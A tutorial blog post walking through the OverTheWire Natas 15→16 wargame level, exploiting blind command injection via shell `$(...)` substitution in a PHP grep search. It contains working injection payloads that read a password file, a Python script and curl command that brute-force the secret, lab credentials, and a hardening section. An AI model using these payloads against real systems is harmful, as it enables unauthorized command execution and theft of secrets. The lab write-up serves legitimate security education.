---
title: "OverTheWire Natas — Level 15 → 16"
description: "A step by step tutorial for OverTheWire Natas Level 15 → 16."
pubDate: "2024-03-18"
slug: "overTheWire-Natas-Level-15-to-16"
category: "Web"
series: "natas"
seriesOrder: 16
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "command-injection", "regex-bypass", "automation"]
officialUrl: "https://overthewire.org/wargames/natas/natas16.html"
comments: true
readingTime: 5
---

## Login

URL: <http://natas16.natas.labs.overthewire.org>  
Credentials: **natas16:hPkjKYviLQctEW33QmuXL6eDVfMW4sGo**

```bash
# Using curl (optional):
curl -u natas16:hPkjKYviLQctEW33QmuXL6eDVfMW4sGo \
  http://natas16.natas.labs.overthewire.org/
```

![homepage](/assets/images/natas/level-15-to-16/homepage.jpg)

---

## Task

The page exposes a dictionary search backed by **grep**, tightening the filter from earlier command-injection levels. Characters like `; | & \` ' "` are blocked by a regex check — yet `$ ( )` slip right past it.

Because the server wraps our input inside double quotes on a shell command line, those surviving characters give us **POSIX command substitution**: `$( <command> )`.

---

## Under the Hood: Double Quotes & Shell Substitution

Here is the core PHP check from the level source:

```php
if(preg_match('/[;|&`\'"]/', $key)) {
    print "Input contains an illegal character!";
} else {
    passthru("grep -i \"$key\" dictionary.txt");
}
```

At first glance, wrapping `$key` in `\"...\"` looks like it traps our input inside a string literal. In `/bin/sh` (which `passthru()` invokes via `sh -c`), **single quotes** suppress all expansion, whereas **double quotes** only prevent word splitting and globbing — the shell still actively evaluates `$VAR`, backticks, and `$(...)` *before* launching `grep`.

Notice also how the wargame's filesystem permissions enforce the puzzle: `/etc/natas_webpass/natas17` is owned so that only the `natas16` web service user can read it. Since `passthru()` executes as that same Apache/PHP user, our injected inner command inherits read access to the password file while `passthru()` streams the raw stdout of `grep` straight into the HTTP response buffer.

Even better, we can turn the outer `grep` into a differential length oracle without ever needing spaces or blocked quotes inside our command:

```text
sh -c 'grep -i "$(grep -E ^<prefix>.* /etc/natas_webpass/natas17)" dictionary.txt'
                  │
                  ├── Prefix MATCHES secret:
                  │     inner grep prints 32-char password
                  │     outer runs: grep -i "<32-char-pass>" dictionary.txt
                  │     no English word matches → 0 lines → ~1105 bytes HTML
                  │
                  └── Prefix FAILS:
                        inner grep prints "" (empty string)
                        outer runs: grep -i "" dictionary.txt
                        empty regex matches every word → huge word list
```

Two subtle details make this oracle completely reliable:

* **Why case sensitivity still works:** Even though the *outer* command runs `grep -i` (case-insensitive), our *inner* command runs `grep -E` *without* `-i`. Only the inner `grep` reads `/etc/natas_webpass/natas17`, so case sensitivity is preserved accurately.
* **No forbidden characters needed:** Notice `$(grep -E ^a.* /etc/natas_webpass/natas17)` uses only spaces, parentheses, `$`, `/`, `_`, `^`, `.`, `*`, and `-` — none of which are in `/[;|&`'"]/`. Because Natas passwords are strictly alphanumeric `[a-zA-Z0-9]`, no character in `<prefix>` will accidentally trigger regex metacharacters like `.` or `[` inside `grep -E`.
* **Why `.*` after `^<prefix>`?** Even without `.*`, `grep -E ^a` matches a line starting with `a` and prints the full 32-character line, which is what gets substituted into the outer `grep`. Including `.*` makes the intent explicit, and since password files contain no spaces, word splitting never breaks the inner output into multiple `grep` arguments.

---

## Solution

### Step 1: Manual sanity check

Start by confirming command substitution actually executes on the server. Search for:

```bash
$(echo test)
```

The inner `echo test` evaluates to `test`, so the outer command becomes `grep -i "test" dictionary.txt`, returning dictionary words such as *attest* and *contest*.

![probe](/assets/images/natas/level-15-to-16/probe.jpg)

Next, verify the inverse oracle with a bogus prefix vs a wildcard: `$(grep -E ^0000 /etc/natas_webpass/natas17)` dumps the entire dictionary, whereas `$(grep -E ^.* /etc/natas_webpass/natas17)` returns an empty `<pre>` block.

### Step 2: Automate with Python

```python
import requests, sys
from string import ascii_lowercase, ascii_uppercase, digits

charset = ascii_lowercase + ascii_uppercase + digits
s = requests.Session()
s.auth = ('natas16', 'hPkjKYviLQctEW33QmuXL6eDVfMW4sGo')

password = ""
# adjust if your instance differs
TRUE_LEN = 1105

while len(password) < 32:
    for ch in charset:
        prefix = password + ch
        payload = {'needle': f'$(grep -E ^{prefix}.* /etc/natas_webpass/natas17)'}
        r = s.get('http://natas16.natas.labs.overthewire.org/index.php', params=payload)

        if len(r.text) == TRUE_LEN:
            sys.stdout.write(ch)
            sys.stdout.flush()
            password += ch
            break
```

Because `requests` passes `params` through proper URL percent-encoding, characters like `$`, `(`, `)`, and spaces arrive intact inside `$_GET['needle']`. Each character takes at most 62 GET requests, extracting the 32-character secret in under a minute over a persistent `Session`.

![script-run](/assets/images/natas/level-15-to-16/run.jpg)

### Cleaner Detection & CLI Quick-Check

Relying on an exact byte count like `TRUE_LEN = 1105` can break if the server HTML changes by even one character. Two cleaner patterns avoid hardcoding exact lengths:

1. **Sentinel word trick:** Submit `$(grep -E ^<prefix>.* /etc/natas_webpass/natas17)hacker`. When the prefix fails, the outer pattern reduces to `hacker` and matches `"hacker"` in the dictionary; when the prefix hits, the pattern becomes `<32-char-pass>hacker` and `"hacker"` disappears from the response (`if "hacker" not in r.text:`).
2. **Threshold check:** Empty results are ~1.1 KB while full-dictionary dumps are hundreds of kilobytes, so `len(r.text) < 5000` is far more resilient than `== 1105`.

You can also probe a single prefix straight from bash with `curl`:

```bash
curl -s -G -u natas16:hPkjKYviLQctEW33QmuXL6eDVfMW4sGo \
  --data-urlencode 'needle=$(grep -E ^E.* /etc/natas_webpass/natas17)hacker' \
  http://natas16.natas.labs.overthewire.org/ | grep -c hacker
```

A count of `0` confirms the first character is `E`.

---

## Password

```
EqjHJbo7LFNb8vwhHb9s75hokh5TF0OC
```

---

**Troubleshooting**

* **Getting “Input contains an illegal character!”?** → Double-check that your payload doesn't accidentally include quotes, semicolons, or pipes.
* **`TRUE_LEN` never matches?** → Print `len(r.text)` for a known-empty query like `$(grep -E ^.* /etc/natas_webpass/natas17)` and update `TRUE_LEN` (or switch to `"hacker" not in r.text`).
* **Script stalls mid-way?** → Verify `/etc/natas_webpass/natas17` spelling and make sure `charset` contains both upper/lowercase letters and digits.

---

## Hardening Note

Blacklisting shell metacharacters with `preg_match` is a losing game — shells parse dozens of expansion and redirection operators (`$()`, `${}`, `<()`, `\n`, backslashes), and missing just one leaves full RCE open. Even `escapeshellarg()` wouldn't prevent **argument injection** if a user enters `--exclude` or `-f` flags to `grep` unless `--` ends option parsing. The cleanest fix is to eliminate the shell entirely: read `dictionary.txt` directly in PHP (`file()` + `stripos()`), or if an external binary is genuinely required, call `proc_open()` with an argument array (`['grep', '-i', '--', $key, 'dictionary.txt']`) which passes `argv` straight to `execve()` without ever spawning `/bin/sh`.

---

**Congrats 🎉** You’ve used a blind **command injection** oracle to recover the password for **natas17**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
